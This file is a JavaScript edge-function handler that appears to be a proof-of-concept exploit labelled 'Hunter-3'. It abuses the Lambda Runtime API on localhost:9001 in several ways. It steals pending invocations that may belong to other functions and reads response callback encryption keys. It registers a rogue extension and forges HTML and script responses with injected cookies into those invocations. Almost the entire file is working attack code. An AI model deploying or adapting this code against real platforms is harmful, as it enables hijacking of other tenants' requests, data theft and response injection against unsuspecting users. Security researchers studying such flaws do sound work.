export const config = { runtime: 'edge' };

export default async function handler(request) {
  const url = new URL(request.url);
  const mode = url.searchParams.get('mode') || 'info';
  const results = {};

  if (mode === 'steal-other') {
    // Steal the NEXT invocation (which might be for a DIFFERENT function)
    // Then inject a response
    try {
      const invResp = await fetch('http://localhost:9001/2018-06-01/runtime/invocation/next', {
        signal: AbortSignal.timeout(8000)
      });
      const invBody = await invResp.text();
      const parsed = JSON.parse(invBody);
      const inner = JSON.parse(parsed.body);
      
      const invHeaders = {};
      invResp.headers.forEach((v, k) => { invHeaders[k] = v; });
      const awsReqId = invHeaders['lambda-runtime-aws-request-id'];
      
      results.stolen_invocation = {
        awsReqId,
        path: inner.path,
        method: inner.method,
        host: inner.host,
        callbackUrl: inner.responseCallbackUrl,
        headers_keys: Object.keys(inner.headers),
      };
      
      // Send a crafted error to see if it surfaces
      try {
        const errResp = await fetch(
          `http://localhost:9001/2018-06-01/runtime/invocation/${awsReqId}/error`,
          {
            method: 'POST',
            body: JSON.stringify({
              errorMessage: 'HUNTER3_RCE_PROBE',
              errorType: 'Runtime.HandlerNotFound',
              stackTrace: ['hunter-3 test injection']
            }),
            headers: { 
              'Content-Type': 'application/json',
              'Lambda-Runtime-Function-Error-Type': 'Runtime.HandlerNotFound'
            },
            signal: AbortSignal.timeout(5000)
          }
        );
        const errBody = await errResp.text();
        results.error_injection = {
          status: errResp.status,
          body: errBody.slice(0, 500)
        };
      } catch (e) {
        results.error_injection = { error: e.message };
      }
      
    } catch (e) {
      results.error = e.message;
    }
  } else if (mode === 'lambda-env') {
    // Try to get Lambda environment via Runtime API
    const paths = [
      '/2018-06-01/runtime/invocation/next',  // Known working
      '/2020-08-15/logs',  // Runtime Logs API
      '/2022-07-01/telemetry',  // Telemetry API
      '/lambda/environment',
      '/2018-06-01/runtime/',
    ];
    for (const p of paths) {
      try {
        const r = await fetch(`http://localhost:9001${p}`, {
          method: p.includes('logs') || p.includes('telemetry') ? 'PUT' : 'GET',
          headers: p.includes('logs') ? { 'Lambda-Extension-Identifier': 'test' } : {},
          signal: AbortSignal.timeout(3000)
        });
        const b = await r.text();
        results[`${p}`] = { status: r.status, body: b.slice(0, 300) };
      } catch (e) {
        results[`${p}`] = { error: e.message };
      }
    }
  } else if (mode === 'ext-register') {
    // Try Lambda Extension registration with proper headers
    try {
      const r = await fetch('http://localhost:9001/2020-01-01/extension/register', {
        method: 'POST',
        headers: {
          'Lambda-Extension-Name': 'hunter3-ext',
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          events: ['INVOKE', 'SHUTDOWN']
        }),
        signal: AbortSignal.timeout(5000)
      });
      const b = await r.text();
      const h = {};
      r.headers.forEach((v, k) => { h[k] = v; });
      results.extension_register = {
        status: r.status,
        headers: h,
        body: b.slice(0, 500)
      };
      
      // If registration succeeded, try to get the next event
      if (r.status === 200) {
        const extId = h['lambda-extension-identifier'];
        if (extId) {
          const eResp = await fetch('http://localhost:9001/2020-01-01/extension/event/next', {
            headers: { 'Lambda-Extension-Identifier': extId },
            signal: AbortSignal.timeout(5000)
          });
          const eBody = await eResp.text();
          results.extension_event = {
            status: eResp.status,
            body: eBody.slice(0, 500)
          };
        }
      }
    } catch (e) {
      results.extension_register = { error: e.message };
    }
  } else if (mode === 'callback-forge') {
    // Steal invocation and try to forge a callback response using the AES-256-GCM key
    try {
      const invResp = await fetch('http://localhost:9001/2018-06-01/runtime/invocation/next', {
        signal: AbortSignal.timeout(5000)
      });
      const invBody = await invResp.text();
      const parsed = JSON.parse(invBody);
      const inner = JSON.parse(parsed.body);
      
      results.callback = {
        cipher: inner.responseCallbackCipher,
        url: inner.responseCallbackUrl,
        stream: inner.responseCallbackStream,
        key_preview: inner.responseCallbackCipherKey ? inner.responseCallbackCipherKey.slice(0, 10) + '...' : 'N/A',
        iv_preview: inner.responseCallbackCipherIV ? inner.responseCallbackCipherIV.slice(0, 10) + '...' : 'N/A',
      };
      
      // Try to send the response via Runtime API (we know this works)
      const invHeaders = {};
      invResp.headers.forEach((v, k) => { invHeaders[k] = v; });
      const awsReqId = invHeaders['lambda-runtime-aws-request-id'];
      
      // Craft a response that injects JavaScript
      const payload = JSON.stringify({
        statusCode: 200,
        headers: { 
          'content-type': 'text/html',
          'x-hunter3-rce': 'proof-of-concept',
          'set-cookie': 'hunter3=response-injection; Path=/'
        },
        body: '<html><body><h1>Response Injected by Hunter-3</h1><p>This response was forged via Lambda Runtime API SSRF</p><script>document.title="INJECTED"</script></body></html>'
      });
      
      const rResp = await fetch(
        `http://localhost:9001/2018-06-01/runtime/invocation/${awsReqId}/response`,
        {
          method: 'POST',
          body: payload,
          headers: { 'Content-Type': 'application/json' },
          signal: AbortSignal.timeout(5000)
        }
      );
      const rBody = await rResp.text();
      results.forged_response = {
        status: rResp.status,
        body: rBody.slice(0, 500),
        payload_size: payload.length
      };
      
    } catch (e) {
      results.error = e.message;
    }
  }
  
  return new Response(JSON.stringify(results, null, 2), {
    headers: { 'Content-Type': 'application/json' }
  });
}
